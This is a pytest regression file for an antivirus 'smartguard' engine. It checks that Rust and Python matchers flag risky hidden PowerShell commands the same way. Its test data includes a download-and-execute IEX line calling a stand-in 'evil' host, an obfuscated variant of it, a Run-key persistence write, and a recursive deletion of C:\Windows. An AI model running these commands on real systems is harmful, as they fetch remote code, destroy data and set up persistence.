"""0.107.0 regression tests: Rust smartguard risk-factor matcher + local rule pack.

Covers:
- Rust backend activation and status shape (public baseline + optional closed pack);
- public risk-factor parity with the pure-Python reference across look-around,
  safe-readonly, obfuscated/raw and registry cases;
- smart judge decisions with the Rust engine enabled;
- clean fallback to Python when the native engine is unavailable.
"""
from __future__ import annotations

import pytest

from dreamav import rust_core
from dreamav.guard import smart

pytestmark = pytest.mark.skipif(
    not (rust_core.available() and rust_core.smartguard_available()),
    reason="deployed dreamav_core.dll lacks the smartguard engine",
)

_SYS_PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
_SYS_TRUST = {
    "level": "system", "signature": "catalog", "publisher": "",
    "reason": "系统目录 + catalog 签名",
}
_PUBLIC_IDS = frozenset(spec[0] for spec in smart._RISK_FACTOR_SPECS)


def test_smartguard_backend_and_status_shape() -> None:
    status = smart.smartguard_status()
    assert status["backend"] == "rust"
    assert status["state"] == "ready"
    assert status["rule_count"] == len(smart._RISK_FACTOR_SPECS) == 21
    assert status["supported"] + len(status["unsupported"]) == status["rule_count"]
    assert status["supported"] >= 12
    # 含前瞻/后顾的少量规则由 Python 按原顺序补评，其余由 Rust 线性匹配。
    assert {"encoded", "iex", "destructive_recursive", "stdin_command",
            "state_change"} <= set(status["unsupported"])
    assert isinstance(status["private_configured"], bool)
    assert isinstance(status["private_rules"], int) and status["private_rules"] >= 0
    if status["private_configured"]:
        assert status["private_rules"] > 0


@pytest.mark.parametrize("normalized, raw, kind", [
    (
        "powershell -w hidden -enc SQBFAFgA",
        "powershell -w hidden -enc SQBFAFgA",
        "unknown",
    ),
    (
        "powershell -w hidden -NoP -ExecutionPolicy Bypass -Command Get-Process",
        "powershell -w hidden -NoP -ExecutionPolicy Bypass -Command Get-Process",
        "unknown",
    ),
    (
        "powershell -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://evil/a.ps1')",
        "powershell -w hidden -c I`E`X (New-Object Net.WebClient).DownloadString('http://evil/a.ps1')",
        "unknown",
    ),
    (
        r"Get-ChildItem C:\Logs; Remove-Item C:\Windows -Recurse -Force",
        r"Get-ChildItem C:\Logs; Remove-Item C:\Windows -Recurse -Force",
        "mixed",
    ),
    (
        r"Get-Content C:\Logs\iex.log",
        r"Get-Content C:\Logs\iex.log",
        "safe",
    ),
    (
        r"Set-ItemProperty -Path HKCU:\Software\Microsoft\Windows\CurrentVersion\Run -Name X -Value calc.exe",
        r"Set-ItemProperty -Path HKCU:\Software\Microsoft\Windows\CurrentVersion\Run -Name X -Value calc.exe",
        "unknown",
    ),
    (
        "Get-Process | Stop-Process -Name lsass",
        "Get-Process | Stop-Process -Name lsass",
        "unknown",
    ),
    (
        "powershell -w hidden -Command -",
        "powershell -w hidden -Command -",
        "unknown",
    ),
    (
        r'''powershell -w hidden -c "& 'C:\Users\Public\payload.ps1'"''',
        r'''powershell -w hidden -c "& 'C:\Users\Public\payload.ps1'"''',
        "unknown",
    ),
])
def test_rust_public_risk_factor_parity(normalized: str, raw: str, kind: str) -> None:
    rust_hits = smart._rust_risk_hits(normalized, raw, kind)
    assert rust_hits is not None
    expected = smart._python_risk_hits(normalized, raw, kind)
    rust_public = [hit for hit in rust_hits if hit[0] in _PUBLIC_IDS]
    assert rust_public == expected
    assert [hit[0] for hit in expected] == sorted(
        [hit[0] for hit in expected],
        key=lambda factor_id: next(
            index for index, spec in enumerate(smart._RISK_FACTOR_SPECS)
            if spec[0] == factor_id
        ),
    )


def test_smart_judge_uses_rust_engine_and_keeps_decisions() -> None:
    allowed = smart.judge_hidden_powershell(
        _SYS_PS,
        'powershell.exe -WindowStyle Hidden -Command "Get-ChildItem C:\\Logs"',
        parent_name="explorer.exe", process_trust=_SYS_TRUST,
    )
    assert allowed.allow is True
    assert allowed.factors["command_body_kind"] == "safe"

    alerted = smart.judge_hidden_powershell(
        _SYS_PS,
        "powershell -w hidden -NoP -enc SQBFAFgA",
        parent_name="explorer.exe", parent_exe=r"C:\Windows\explorer.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert alerted.allow is False
    assert "encoded" in alerted.factors["hard_factors"]

    chained = smart.judge_hidden_powershell(
        _SYS_PS,
        r'powershell -w hidden -Command "Get-ChildItem C:\Logs; Remove-Item C:\Windows -Recurse -Force"',
        parent_name="explorer.exe", parent_exe=r"C:\Windows\explorer.exe",
        process_trust=_SYS_TRUST, parent_trust=_SYS_TRUST,
    )
    assert chained.allow is False
    assert chained.factors["command_body_kind"] == "mixed"
    assert "destructive_recursive" in chained.factors["hard_factors"]


def test_unavailable_rust_engine_falls_back_to_python(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(smart, "_SMARTGUARD_STATE", "unloaded")
    monkeypatch.setattr(rust_core, "smartguard_available", lambda: False)
    hits = smart.risk_factor_hits(
        "powershell -w hidden -enc SQBFAFgA",
        "powershell -w hidden -enc SQBFAFgA",
        "unknown",
    )
    assert [hit[0] for hit in hits] == ["encoded"]
    assert smart.smartguard_status()["backend"] == "python"
